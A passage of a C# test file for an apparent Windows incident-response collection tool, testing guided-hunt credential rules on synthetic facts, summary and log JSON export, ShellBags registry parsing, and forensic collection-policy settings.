                CreateFact("SC1", t1, "StoredCredential", "StoredCredentialObserved", "User", @"CONTOSO\\alice", "CredentialTarget", "Domain:target=TERMSRV/FILE01", "TargetServer", "FILE01", "Workstation", "FILE01"),
                CreateFact("KT1", t2, "KerberosTicketCache", "KerberosTicketCached", "User", "alice", "ServiceName", "cifs/FILE01.contoso.local @ CONTOSO.LOCAL", "TargetServer", "FILE01.contoso.local", "Workstation", "FILE01.contoso.local"),
                CreateFact("NR1", t3, "NetworkResource", "NetworkResourceConnectionObserved", "User", @"CONTOSO\\alice", "RemoteName", @"\\\\FILE01\\Tools", "Workstation", "FILE01", "ShareName", "Tools"));

            host.FactStore.BuildEntityIndex();
            GuidedHuntResult result = GuidedHuntPack.Evaluate(host, true);
            return result != null &&
                result.RuleMatches.Any(r => r != null && string.Equals(r.Id, "GH-CRED-001", StringComparison.Ordinal)) &&
                result.HypothesisTemplates.Any(h => h != null && string.Equals(h.Id, "GH-HYP-CRED", StringComparison.Ordinal));
        }

        private static bool SummaryExport_serialize_preserves_summary_v3_schema()
        {
            var payload = new SummaryPayload
            {
                GeneratedAt = "2026-04-08T10:00:00Z",
                ExportSchema = "summary_v3",
                AnalysisMode = "facts_only",
                Host = "HostA",
                CaseId = "CaseA",
                CollectionCoverage = new CollectionCoverageReport { OverallStatus = "partial", Host = "HostA", Steps = new List<CollectionCoverageStep>() },
                MemoryAcquisition = new MemoryAcquisitionRecord { Status = "skipped", Detail = "not configured" },
                MemoryAnalysis = new MemoryAnalysisRecord { Status = "skipped", Detail = "not configured" },
                FactSourceCounts = new Dictionary<string, int> { { "EventLog:Security", 2 } },
                EntityTypeCounts = new Dictionary<string, int> { { "Path", 1 } },
                ParserNotes = new List<string> { "note" },
                FactSamples = new List<Fact>()
            };

            payload.CollectionModeProfile = CollectionModeProfileHelper.TriageFast;
            string json = SummaryExport.Serialize(payload);
            return json.IndexOf("\"export_schema\":\"summary_v3\"", StringComparison.OrdinalIgnoreCase) >= 0
                && json.IndexOf("\"analysis_mode\":\"facts_only\"", StringComparison.OrdinalIgnoreCase) >= 0
                && json.IndexOf("\"collection_mode_profile\":\"TriageFast\"", StringComparison.Ordinal) >= 0
                && json.IndexOf("\"memory_acquisition\"", StringComparison.OrdinalIgnoreCase) >= 0
                && json.IndexOf("\"memory_analysis\"", StringComparison.OrdinalIgnoreCase) >= 0
                && json.IndexOf("\"collection_coverage\"", StringComparison.OrdinalIgnoreCase) >= 0;
        }

        private static bool SummaryExport_serialize_handles_minvalue_fact_time()
        {
            var payload = new SummaryPayload
            {
                GeneratedAt = "2026-04-08T10:05:00Z",
                ExportSchema = "summary_v3",
                AnalysisMode = "facts_only",
                Host = "HostA",
                CaseId = "CaseA",
                FactSamples = new List<Fact>
                {
                    CreateFact("A1", DateTime.MinValue, "Amcache", "Observed", "Path", @"C:\Temp\bad.exe")
                },
                ParserNotes = new List<string> { "note" }
            };
            payload.FactSamples[0].ParserNote = "Time unavailable; parser note should survive summary export.";
            payload.FactSamples[0].FallbackUsed = true;

            string json = SummaryExport.Serialize(payload);
            return !string.IsNullOrWhiteSpace(json) &&
                json.IndexOf("\"fact_samples\"", StringComparison.OrdinalIgnoreCase) >= 0 &&
                json.IndexOf("bad.exe", StringComparison.OrdinalIgnoreCase) >= 0;
        }

        private static bool SummaryExport_serialize_includes_guided_hunt()
        {
            var payload = new SummaryPayload
            {
                GeneratedAt = "2026-04-08T10:06:00Z",
                ExportSchema = "summary_v3",
                AnalysisMode = "facts_only",
                Host = "HostA",
                CaseId = "CaseA",
                GuidedHunt = new GuidedHuntResult
                {
                    Enabled = true,
                    Host = "HostA",
                    FactCountEvaluated = 2,
                    RuleMatches = new List<GuidedHuntRuleMatch>
                    {
                        new GuidedHuntRuleMatch
                        {
                            Id = "GH-RDP-001",
                            Title = "Remote interactive logon session observed",
                            AttackTechniqueId = "T1021.001"
                        }
                    },
                    HypothesisTemplates = new List<GuidedHuntHypothesisTemplate>
                    {
                        new GuidedHuntHypothesisTemplate
                        {
                            Id = "GH-HYP-RDP",
                            Title = "Validate remote desktop usage"
                        }
                    }
                },
                FactSamples = new List<Fact>()
            };

            string json = SummaryExport.Serialize(payload);
            return json.IndexOf("\"guided_hunt\"", StringComparison.OrdinalIgnoreCase) >= 0 &&
                json.IndexOf("\"GH-RDP-001\"", StringComparison.Ordinal) >= 0 &&
                json.IndexOf("\"GH-HYP-RDP\"", StringComparison.Ordinal) >= 0;
        }

        private static bool ParserNoteSummary_includes_non_amcache_sources()
        {
            var facts = new List<Fact>();
            Fact usnFact = CreateFact("U1", DateTime.MinValue, "USN", "Observed", "Path", @"C:\Temp\a.txt");
            usnFact.ParserNote = "USN row lacked a stable full path.";
            usnFact.FallbackUsed = true;
            facts.Add(usnFact);

            Fact shimFact = CreateFact("S1", DateTime.MinValue, "ShimCache", "Observed", "Path", @"C:\Temp\b.exe");
            shimFact.ParserNote = "Path reconstructed from ShimCache binary entry stream.";
            shimFact.FallbackUsed = true;
            facts.Add(shimFact);

            List<string> notes = ParserNoteSummaryBuilder.BuildFactParserNoteLines(facts, 10);
            return notes.Any(v => v.IndexOf("USN note: USN row lacked a stable full path.", StringComparison.OrdinalIgnoreCase) >= 0) &&
                notes.Any(v => v.IndexOf("ShimCache note: Path reconstructed from ShimCache binary entry stream.", StringComparison.OrdinalIgnoreCase) >= 0);
        }

        private static bool SummaryTab_includes_parser_notes_section()
        {
            MainForm form = null;
            CaseData host = null;
            try
            {
                Fact usnFact = CreateFact("U1", DateTime.MinValue, "USN", "Observed", "Path", @"C:\Temp\a.txt");
                usnFact.ParserNote = "USN row lacked a stable full path.";
                usnFact.FallbackUsed = true;
                host = CreateSyntheticCase("HostA", usnFact);

                form = new MainForm();
                TabPage tab = InvokeCreateSummaryTab(form, host);
                TextBox box = FindDescendantControl<TextBox>(tab);
                string text = box != null ? (box.Text ?? "") : "";
                return text.IndexOf("Parser Notes:", StringComparison.OrdinalIgnoreCase) >= 0 &&
                    text.IndexOf("USN note: USN row lacked a stable full path.", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                if (form != null) form.Dispose();
                if (host != null) TryDeleteDir(host.ExtractPath);
            }
        }

        private static bool Summary_and_html_include_forensic_policy_metadata()
        {
            MainForm form = null;
            CaseData host = null;
            try
            {
                host = CreateSyntheticCase("HostA");
                host.CollectionCoverage = new CollectionCoverageReport
                {
                    OverallStatus = "partial",
                    CollectionModeProfile = CollectionModeProfileHelper.ForensicStrict,
                    OperatorAcknowledgedRisks = true,
                    OutputTargetClass = CollectionImpactPolicy.OutputSystemDisk,
                    RestrictedSteps = new List<string> { CollectionImpactPolicy.DeepScanStep },
                    SkippedByProfile = new List<string> { CollectionImpactPolicy.MemoryAcquisitionStep },
                    Steps = new List<CollectionCoverageStep>
                    {
                        new CollectionCoverageStep
                        {
                            Step = CollectionImpactPolicy.MemoryAcquisitionStep,
                            Status = "skipped",
                            Detail = "Skipped by ForensicStrict profile.",
                            ArtifactsPresent = new List<string>(),
                            ArtifactsMissing = new List<string>()
                        }
                    }
                };

                form = new MainForm();
                TabPage tab = InvokeCreateSummaryTab(form, host);
                TextBox box = FindDescendantControl<TextBox>(tab);
                string text = box != null ? (box.Text ?? "") : "";
                string html = InvokeBuildHtmlReport(form, host);
                return text.IndexOf("Output target class: system_disk", StringComparison.OrdinalIgnoreCase) >= 0 &&
                    text.IndexOf("Operator acknowledged live-response risks: yes", StringComparison.OrdinalIgnoreCase) >= 0 &&
                    text.IndexOf("Skipped by profile: Memory acquisition", StringComparison.OrdinalIgnoreCase) >= 0 &&
                    html.IndexOf("<b>Output target class:</b> system_disk", StringComparison.OrdinalIgnoreCase) >= 0 &&
                    html.IndexOf("<b>Skipped by profile:</b> Memory acquisition", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                if (form != null) form.Dispose();
                if (host != null) TryDeleteDir(host.ExtractPath);
            }
        }

        private static bool HtmlReport_missing_artifact_counts_render_not_found()
        {
            MainForm form = null;
            CaseData host = null;
            try
            {
                host = CreateSyntheticCase("HostA");
                host.CaseID = "CaseA";
                form = new MainForm();
                string html = InvokeBuildHtmlReport(form, host);
                return html.IndexOf("<td>Services</td><td>(not found)</td>", StringComparison.OrdinalIgnoreCase) >= 0 &&
                    html.IndexOf("<td>-1</td>", StringComparison.OrdinalIgnoreCase) < 0;
            }
            finally
            {
                if (form != null) form.Dispose();
                if (host != null) TryDeleteDir(host.ExtractPath);
            }
        }

        private static bool SummaryPayload_missing_artifact_counts_are_zero()
        {
            MainForm form = null;
            CaseData host = null;
            try
            {
                host = CreateSyntheticCase("HostA");
                host.CaseID = "CaseA";
                form = new MainForm();
                SummaryPayload payload = InvokeBuildSummaryPayload(form, host);
                if (payload == null || payload.Counts == null) return false;
                return payload.Counts.ContainsKey("services") &&
                    payload.Counts.ContainsKey("scheduled_tasks") &&
                    payload.Counts.ContainsKey("shellbags") &&
                    payload.Counts["services"] == 0 &&
                    payload.Counts["scheduled_tasks"] == 0 &&
                    payload.Counts["shellbags"] == 0;
            }
            finally
            {
                if (form != null) form.Dispose();
                if (host != null) TryDeleteDir(host.ExtractPath);
            }
        }

        private static bool ShellBagsParser_DecodeShellItemBlob_ascii_segment()
        {
            byte[] bytes = new byte[] { 0x0a, 0x00, 0x31, (byte)'T', (byte)'e', (byte)'s', (byte)'t', 0x00, 0x00, 0x00 };
            var dec = ShellBagsParser.DecodeShellItemBlob(bytes);
            return dec != null && string.Equals(dec.Path, "Test", StringComparison.Ordinal);
        }

        private static bool ShellBagsParser_TryEnsureShellBagsCsv_writes_csv()
        {
            string root = CreateTempDir("IRCollectShellBags_");
            try
            {
                string regDir = Path.Combine(root, "Registry");
                Directory.CreateDirectory(regDir);
                string regPath = Path.Combine(regDir, "ShellBags_S-1-5-21-111.reg");
                var sb = new StringBuilder();
                sb.AppendLine("Windows Registry Editor Version 5.00");
                sb.AppendLine();
                sb.AppendLine("[HKEY_USERS\\S-1-5-21-111\\SOFTWARE\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\BagMRU\\0]");
                sb.AppendLine("\"1\"=hex:0a,00,31,54,65,73,74,00,00,00");
                File.WriteAllText(regPath, sb.ToString(), new UTF8Encoding(false));
                string detail;
                int n = ShellBagsParser.TryEnsureShellBagsCsv(root, true, out detail);
                string csv = Path.Combine(regDir, ArtifactNames.ShellBagsCsv);
                if (n <= 0 || !File.Exists(csv)) return false;
                string text = File.ReadAllText(csv, Encoding.UTF8);
                return text.IndexOf("DecodedPath", StringComparison.OrdinalIgnoreCase) >= 0
                    && text.IndexOf("Test", StringComparison.Ordinal) >= 0;
            }
            finally
            {
                TryDeleteDir(root);
            }
        }

        private static bool ShellBags_ReadLogicalLines_hex_continuation_strips_backslashes()
        {
            string sample =
                "Windows Registry Editor Version 5.00\r\n\r\n" +
                "[HKEY_USERS\\S-1-5-21\\Shell\\BagMRU\\0]\r\n" +
                "\"1\"=hex:0a,00,\\\r\n" +
                "  31,54,65,73,74,00,\\\r\n" +
                "  00,00\r\n";
            List<string> lines = ShellBagsParser.ReadLogicalLinesFromText(sample);
            bool hasMergedHex = false;
            foreach (string line in lines)
            {
                if (line == null || line.IndexOf("\"1\"=hex:", StringComparison.Ordinal) < 0) continue;
                if (line.IndexOf('\\') >= 0) return false;
                if (line.IndexOf("\"1\"=hex:0a,00,31,54,65,73,74,00,00,00", StringComparison.Ordinal) >= 0)
                    hasMergedHex = true;
            }
            return hasMergedHex;
        }

        private static bool ShellBagsParser_TryEnsureShellBagsCsv_multiline_hex_decodes_path()
        {
            string root = CreateTempDir("IRCollectShellBagsML_");
            try
            {
                string regDir = Path.Combine(root, "Registry");
                Directory.CreateDirectory(regDir);
                string regPath = Path.Combine(regDir, "ShellBags_S-1-5-21-ml.reg");
                var sb = new StringBuilder();
                sb.AppendLine("Windows Registry Editor Version 5.00");
                sb.AppendLine();
                sb.AppendLine("[HKEY_USERS\\S-1-5-21-ml\\SOFTWARE\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\BagMRU\\0]");
                sb.AppendLine("\"1\"=hex:0a,00,\\");
                sb.AppendLine("  31,54,65,73,74,00,\\");
                sb.AppendLine("  00,00");
                File.WriteAllText(regPath, sb.ToString(), new UTF8Encoding(false));
                string detail;
                int n = ShellBagsParser.TryEnsureShellBagsCsv(root, true, out detail);
                string csv = Path.Combine(regDir, ArtifactNames.ShellBagsCsv);
                if (n <= 0 || !File.Exists(csv)) return false;
                string text = File.ReadAllText(csv, Encoding.UTF8);
                return text.IndexOf("Test", StringComparison.Ordinal) >= 0;
            }
            finally
            {
                TryDeleteDir(root);
            }
        }

        private static bool ShellBagsParser_BagsShell_key_without_Shell_segment()
        {
            string root = CreateTempDir("IRCollectShellBagsBags_");
            try
            {
                string regDir = Path.Combine(root, "Registry");
                Directory.CreateDirectory(regDir);
                string regPath = Path.Combine(regDir, "ShellBags_S-1-5-21-bags.reg");
                var sb = new StringBuilder();
                sb.AppendLine("Windows Registry Editor Version 5.00");
                sb.AppendLine();
                sb.AppendLine("[HKEY_USERS\\S-1-5-21-bags\\Software\\Microsoft\\Windows\\Bags\\7\\Shell]");
                sb.AppendLine("\"Shell\"=hex:0a,00,31,42,61,67,73,00,00,00");
                File.WriteAllText(regPath, sb.ToString(), new UTF8Encoding(false));
                string detail;
                int n = ShellBagsParser.TryEnsureShellBagsCsv(root, true, out detail);
                string csv = Path.Combine(regDir, ArtifactNames.ShellBagsCsv);
                if (n <= 0 || !File.Exists(csv)) return false;
                string text = File.ReadAllText(csv, Encoding.UTF8);
                return text.IndexOf("Bags", StringComparison.Ordinal) >= 0
                    && text.IndexOf("BagMRU", StringComparison.OrdinalIgnoreCase) < 0;
            }
            finally
            {
                TryDeleteDir(root);
            }
        }

        private static bool ShellBagsParser_BagsShellNoRoam_key()
        {
            string root = CreateTempDir("IRCollectShellBagsNR_");
            try
            {
                string regDir = Path.Combine(root, "Registry");
                Directory.CreateDirectory(regDir);
                string regPath = Path.Combine(regDir, "ShellBags_S-1-5-21-bags.reg");
                var sb = new StringBuilder();
                sb.AppendLine("Windows Registry Editor Version 5.00");
                sb.AppendLine();
                sb.AppendLine("[HKEY_USERS\\S-1-5-21-bags\\Software\\Microsoft\\Windows\\Bags\\7\\ShellNoRoam]");
                sb.AppendLine("\"Shell\"=hex:0a,00,31,5a,5a,00,00,00,00,00");
                File.WriteAllText(regPath, sb.ToString(), new UTF8Encoding(false));
                string detail;
                int n = ShellBagsParser.TryEnsureShellBagsCsv(root, true, out detail);
                string csv = Path.Combine(regDir, ArtifactNames.ShellBagsCsv);
                if (n <= 0 || !File.Exists(csv)) return false;
                string text = File.ReadAllText(csv, Encoding.UTF8);
                return text.IndexOf("ShellNoRoam", StringComparison.OrdinalIgnoreCase) >= 0
                    && text.IndexOf("ZZ", StringComparison.Ordinal) >= 0;
            }
            finally
            {
                TryDeleteDir(root);
            }
        }

        private static bool ShellBagsNormalizer_ToFacts_maps_path_user_sid()
        {
            string dir = CreateTempDir("IRCollectShellBagsNorm_");
            try
            {
                string csv = Path.Combine(dir, ArtifactNames.ShellBagsCsv);
                File.WriteAllText(csv,
                    "Sid,User,BagPath,RegistryKey,ValueName,DecodedPath,MruSlot,LastWriteTime,ParserNote,SourceFile\r\n" +
                    "S-1-5-21-1,S-1-5-21-1,0,,1,TestPath,1,2026-04-08T10:00:00Z,,ShellBags_x.reg\r\n",
                    new UTF8Encoding(false));
                List<Fact> facts = ShellBagsNormalizer.ToFacts(csv);
                if (facts == null || facts.Count != 1) return false;
                Fact f = facts[0];
                if (!string.Equals(f.Action, "FolderBrowsed", StringComparison.Ordinal)) return false;
                if (!string.Equals(f.Source, ShellBagsNormalizer.SourceName, StringComparison.Ordinal)) return false;
                // The live DecodedPath is display text only: kept as a DecodedPath entity and in Details, never as Path.
                bool hasPath = f.EntityRefs != null && f.EntityRefs.Any(e => e != null && e.Type == "DecodedPath" && e.Value == "TestPath") &&
                    !f.EntityRefs.Any(e => e != null && e.Type == "Path") && f.Details.StartsWith("DecodedPath=TestPath; ", StringComparison.Ordinal);
                bool hasUser = f.EntityRefs != null && f.EntityRefs.Any(e => e != null && e.Type == "User" && e.Value == "S-1-5-21-1");
                bool hasSid = f.EntityRefs != null && f.EntityRefs.Any(e => e != null && e.Type == "Sid" && e.Value == "S-1-5-21-1");
                return hasPath && hasUser && hasSid && FactTimeMetadata.HasUsableTime(f.Time);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool TimelineFilter_helpers_honor_minute_precision()
        {
            DateTime value = new DateTime(2026, 4, 8, 10, 15, 42, DateTimeKind.Local);
            DateTime from = MainForm.NormalizeTimelineFilterStart(value);
            DateTime to = MainForm.NormalizeTimelineFilterEnd(value);
            return from == new DateTime(2026, 4, 8, 10, 15, 0, DateTimeKind.Local) &&
                to > new DateTime(2026, 4, 8, 10, 15, 59, 998, DateTimeKind.Local) &&
                to < new DateTime(2026, 4, 8, 10, 16, 0, DateTimeKind.Local);
        }

        private static bool TimelineGraphFocus_matches_entity_refs_before_text_fallback()
        {
            var evt = new MainForm.TimelineEvent
            {
                Time = new DateTime(2026, 4, 8, 10, 0, 0, DateTimeKind.Utc),
                Source = "EventLog:Security",
                Type = "Logon",
                Description = "Unrelated description",
                EntityRefs = new List<EntityRef> { new EntityRef("RemoteIP", "10.0.0.5") }
            };
            bool structuredMatch = MainForm.TimelineEventMatchesGraphFocus(evt, "RemoteIP", "10.0.0.5", "10.0.0.5");

            var fallbackEvt = new MainForm.TimelineEvent
            {
                Time = new DateTime(2026, 4, 8, 10, 1, 0, DateTimeKind.Utc),
                Source = "Activity",
                Type = "Note",
                Description = "contains 10.0.0.5 in plain text",
                EntityRefs = new List<EntityRef>()
            };
            bool textFallbackMatch = MainForm.TimelineEventMatchesGraphFocus(fallbackEvt, "RemoteIP", "10.0.0.5", "10.0.0.5");

            return structuredMatch && textFallbackMatch;
        }

        private static bool FullLogExportJson_includes_memory_and_freshness_host_fields()
        {
            string dir = CreateTempDir("IRCollectFullLogExport_");
            try
            {
                DateTime t1 = new DateTime(2026, 4, 8, 10, 0, 0, DateTimeKind.Utc);
                CaseData host = CreateSyntheticCase("HostA", CreateFact("A1", t1, "EventLog:Security", "ProcessCreated", "Path", @"C:\Temp\bad.exe", "User", @"CONTOSO\alice"));
                host.CaseID = "CaseA";
                host.LoadWarnings.Add("sample warning");
                host.CollectionCoverage = new CollectionCoverageReport
                {
                    OverallStatus = "partial",
                    Host = "HostA",
                    CollectionModeProfile = CollectionModeProfileHelper.ForensicStrict,
                    OperatorAcknowledgedRisks = true,
                    OutputTargetClass = CollectionImpactPolicy.OutputSystemDisk,
                    RestrictedSteps = new List<string> { CollectionImpactPolicy.MemoryAcquisitionStep },
                    SkippedByProfile = new List<string> { CollectionImpactPolicy.MemoryAcquisitionStep },
                    Steps = new List<CollectionCoverageStep>()
                };
                host.FactStoreFreshnessStatus = "current";
                host.FactStoreFreshnessDetail = "cache is current";
                host.MemoryAcquisitionMeta = new MemoryAcquisitionRecord { Status = "skipped", Detail = "not configured" };
                host.MemoryAnalysisMeta = new MemoryAnalysisRecord { Status = "skipped", Detail = "not configured" };

                string outputPath = Path.Combine(dir, "full_log.json");
                FactStorePersistence.ExportFullLogJson(new[] { host }, outputPath);
                string json = File.ReadAllText(outputPath, Encoding.UTF8);

                return json.IndexOf("\"export_schema\":\"full_log_v3\"", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("\"collection_mode_profile\":\"ForensicStrict\"", StringComparison.Ordinal) >= 0
                    && json.IndexOf("\"memory_acquisition\"", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("\"memory_analysis\"", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("\"collection_coverage_status\":\"partial\"", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("\"operator_acknowledged_risks\":true", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("\"output_target_class\":\"system_disk\"", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("\"restricted_steps\":[\"Memory acquisition\"]", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("\"skipped_by_profile\":[\"Memory acquisition\"]", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("\"fact_store_freshness_status\":\"current\"", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("Memory handoff:", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("[Reconciled]", StringComparison.OrdinalIgnoreCase) >= 0
                    && json.IndexOf("[Coverage]", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static CollectionCoverageStep InvokeBuildMemoryAcquisitionCoverageStep(string outputDir, List<string> failedSteps)
        {
            MethodInfo method = typeof(Collector).GetMethod("BuildMemoryAcquisitionCoverageStep", BindingFlags.NonPublic | BindingFlags.Static);
            if (method == null) throw new InvalidOperationException("Collector.BuildMemoryAcquisitionCoverageStep not found.");
            object value = method.Invoke(null, new object[] { outputDir, failedSteps });
            return value as CollectionCoverageStep;
        }

        private static TabPage InvokeCreateSummaryTab(MainForm form, CaseData c)
        {
            MethodInfo method = typeof(MainForm).GetMethod("CreateSummaryTab", BindingFlags.NonPublic | BindingFlags.Instance);
            if (method == null) throw new InvalidOperationException("MainForm.CreateSummaryTab not found.");
            object value = method.Invoke(form, new object[] { c });
            return value as TabPage;
        }

        private static string InvokeBuildHtmlReport(MainForm form, CaseData c)
        {
            MethodInfo method = typeof(MainForm).GetMethod("BuildHtmlReport", BindingFlags.NonPublic | BindingFlags.Instance);
            if (method == null) throw new InvalidOperationException("MainForm.BuildHtmlReport not found.");
            object value = method.Invoke(form, new object[] { c });
            return value as string;
        }

        private static SummaryPayload InvokeBuildSummaryPayload(MainForm form, CaseData c)
        {
            MethodInfo method = typeof(MainForm).GetMethod("BuildSummaryPayload", BindingFlags.NonPublic | BindingFlags.Instance);
            if (method == null) throw new InvalidOperationException("MainForm.BuildSummaryPayload not found.");
            object value = method.Invoke(form, new object[] { c });
            return value as SummaryPayload;
        }

        private static T FindDescendantControl<T>(Control root) where T : Control
        {
            if (root == null) return null;
            T typed = root as T;
            if (typed != null) return typed;
            foreach (Control child in root.Controls)
            {
                T found = FindDescendantControl<T>(child);
                if (found != null) return found;
            }
            return null;
        }

        private static CollectionCoverageStep InvokeBuildMemoryAnalysisCoverageStep(string outputDir, List<string> failedSteps)
        {
            MethodInfo method = typeof(Collector).GetMethod("BuildMemoryAnalysisCoverageStep", BindingFlags.NonPublic | BindingFlags.Static);
            if (method == null) throw new InvalidOperationException("Collector.BuildMemoryAnalysisCoverageStep not found.");
            object value = method.Invoke(null, new object[] { outputDir, failedSteps });
            return value as CollectionCoverageStep;
        }

        private static CollectionCoverageStep InvokeBuildExecutionArtifactsCoverageStep(string outputDir, List<string> failedSteps)
        {
            MethodInfo method = typeof(Collector).GetMethod("BuildExecutionArtifactsCoverageStep", BindingFlags.NonPublic | BindingFlags.Static);
            if (method == null) throw new InvalidOperationException("Collector.BuildExecutionArtifactsCoverageStep not found.");
            object value = method.Invoke(null, new object[] { outputDir, failedSteps });
            return value as CollectionCoverageStep;
        }

        private static CollectionCoverageStep InvokeBuildEventLogCoverageStep(string outputDir, List<string> failedSteps)
        {
            MethodInfo method = typeof(Collector).GetMethod("BuildEventLogCoverageStep", BindingFlags.NonPublic | BindingFlags.Static);
            if (method == null) throw new InvalidOperationException("Collector.BuildEventLogCoverageStep not found.");
            object value = method.Invoke(null, new object[] { outputDir, failedSteps });
            return value as CollectionCoverageStep;
        }

        private static CollectionCoverageReport InvokeBuildCollectionCoverageReport(string outputDir, string evidenceId, List<string> failedSteps, string collectionModeProfile)
        {
            MethodInfo method = typeof(Collector).GetMethod(
                "BuildCollectionCoverageReport",
                BindingFlags.NonPublic | BindingFlags.Static,
                null,
                new Type[] { typeof(string), typeof(string), typeof(List<string>), typeof(string) },
                null);
            if (method == null) throw new InvalidOperationException("Collector.BuildCollectionCoverageReport not found.");
            object value = method.Invoke(null, new object[] { outputDir, evidenceId, failedSteps, collectionModeProfile ?? CollectionModeProfileHelper.Standard });
            return value as CollectionCoverageReport;
        }

        private static bool CollectionModeProfile_normalize_and_cases()
        {
            return string.Equals(CollectionModeProfileHelper.Normalize(null), CollectionModeProfileHelper.Standard, StringComparison.Ordinal) &&
                string.Equals(CollectionModeProfileHelper.Normalize(" triagefast "), CollectionModeProfileHelper.TriageFast, StringComparison.Ordinal) &&
                string.Equals(CollectionModeProfileHelper.Normalize("FORENSICSTRICT"), CollectionModeProfileHelper.ForensicStrict, StringComparison.Ordinal) &&
                string.Equals(CollectionModeProfileHelper.Normalize("nope"), CollectionModeProfileHelper.Standard, StringComparison.Ordinal);
        }

        private static bool CollectionModeProfile_forensic_strict_blocks_outbound_helpers()
        {
            var cfg = new ConfigManager();
            cfg.Set("CollectionModeProfile", CollectionModeProfileHelper.ForensicStrict);
            return CollectionModeProfileHelper.BlocksAiAnalyze(cfg) && CollectionModeProfileHelper.BlocksOutboundZipUpload(cfg);
        }

        private static bool CollectionModeProfile_standard_allows_outbound_helpers()
        {
            var cfg = new ConfigManager();
            cfg.Set("CollectionModeProfile", CollectionModeProfileHelper.Standard);
            return !CollectionModeProfileHelper.BlocksAiAnalyze(cfg) && !CollectionModeProfileHelper.BlocksOutboundZipUpload(cfg);
        }

        private static bool CollectionCoverage_report_includes_mode_profile()
        {
            string dir = CreateTempDir("IRCollectCoverProfile_");
            try
            {
                File.WriteAllText(Path.Combine(dir, ArtifactNames.SystemInfoTxt), "ok", new UTF8Encoding(false));
                CollectionCoverageReport report = InvokeBuildCollectionCoverageReport(dir, "CaseB", new List<string>(), CollectionModeProfileHelper.ForensicStrict);
                return report != null &&
                    string.Equals(report.CollectionModeProfile, CollectionModeProfileHelper.ForensicStrict, StringComparison.Ordinal);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool CollectionImpactPolicy_classifies_system_network_and_unknown_targets()
        {
            string systemTarget = Path.Combine(Environment.SystemDirectory, "IR_Output_policy_test");
            return string.Equals(
                    CollectionImpactPolicy.ClassifyOutputTarget(systemTarget),
                    CollectionImpactPolicy.OutputSystemDisk,
                    StringComparison.Ordinal) &&
                string.Equals(
                    CollectionImpactPolicy.ClassifyOutputTarget(@"\\server\share\case"),
                    CollectionImpactPolicy.OutputNetwork,
                    StringComparison.Ordinal) &&
                string.Equals(
                    CollectionImpactPolicy.ClassifyOutputTarget(""),
                    CollectionImpactPolicy.OutputUnknown,
                    StringComparison.Ordinal);
        }

        private static bool CollectionImpactPolicy_strict_restricts_enabled_high_impact_steps()
        {
            CollectionRunContext context = CollectionImpactPolicy.CreateForValues(
                CollectionModeProfileHelper.ForensicStrict,
                Path.Combine(Environment.SystemDirectory, "IR_Output_policy_test"),
                true,
                true,
                true,
                true,
                true);

            return context.OperatorAcknowledgedRisks &&
                string.Equals(context.OutputTargetClass, CollectionImpactPolicy.OutputSystemDisk, StringComparison.Ordinal) &&
                context.RestrictedSteps.SequenceEqual(new[]
                {
                    CollectionImpactPolicy.MemoryAcquisitionStep,
                    CollectionImpactPolicy.MemoryAnalysisStep,
                    CollectionImpactPolicy.DeepScanStep
                }) &&
                context.SkippedByProfile.SequenceEqual(new[]
                {
                    CollectionImpactPolicy.MemoryAcquisitionStep,
                    CollectionImpactPolicy.MemoryAnalysisStep
                }) &&
                CollectionImpactPolicy.RequiresOperatorAcknowledgment(context);
        }

        private static bool CollectionImpactPolicy_standard_does_not_restrict_steps()
        {
            CollectionRunContext context = CollectionImpactPolicy.CreateForValues(
                CollectionModeProfileHelper.Standard,
                Path.Combine(Environment.SystemDirectory, "IR_Output_policy_test"),
                false,
                true,
                true,
                true,
                true);

            return context.RestrictedSteps.Count == 0 &&
                context.SkippedByProfile.Count == 0 &&
                !CollectionImpactPolicy.RequiresOperatorAcknowledgment(context);
        }

        private static bool Collector_forensic_strict_without_acknowledgment_is_rejected_before_collection()
        {
            CollectionRunContext context = CollectionImpactPolicy.CreateForValues(
                CollectionModeProfileHelper.ForensicStrict,
                Path.Combine(Environment.SystemDirectory, "IR_Output_policy_test"),
                false,
                true,
                true,
                true,
                true);
            try
            {
                Collector.ValidateCollectionRunContext(context);
                return false;
            }
            catch (InvalidOperationException ex)
            {
                return (ex.Message ?? "").IndexOf("risk acknowledgment", StringComparison.OrdinalIgnoreCase) >= 0;
            }
        }

        private static bool CollectionCoverage_forensic_policy_metadata_round_trips_and_marks_partial()
        {
            string dir = CreateTempDir("IRCollectStrictCoverage_");
            try
            {
                File.WriteAllText(Path.Combine(dir, ArtifactNames.SystemInfoTxt), "ok", new UTF8Encoding(false));
                CollectionRunContext context = CollectionImpactPolicy.CreateForValues(
                    CollectionModeProfileHelper.ForensicStrict,
                    dir,
                    true,
                    true,
                    true,
                    true,
                    true);
                CollectionCoverageReport report = Collector.BuildCollectionCoverageReportForPolicy(
                    dir,
                    "StrictCase",
                    new List<string>(),
                    context);
                string path = Path.Combine(dir, ArtifactNames.CollectionCoverageJson);
                CollectionCoverageSerializer.SaveToFile(report, path);
                CollectionCoverageReport loaded = CollectionCoverageSerializer.LoadFromFile(path);

                return loaded != null &&
                    string.Equals(loaded.CollectionModeProfile, CollectionModeProfileHelper.ForensicStrict, StringComparison.Ordinal) &&
                    loaded.OperatorAcknowledgedRisks &&
                    string.Equals(loaded.OutputTargetClass, context.OutputTargetClass, StringComparison.Ordinal) &&
                    loaded.RestrictedSteps.SequenceEqual(context.RestrictedSteps) &&
                    loaded.SkippedByProfile.SequenceEqual(context.SkippedByProfile) &&
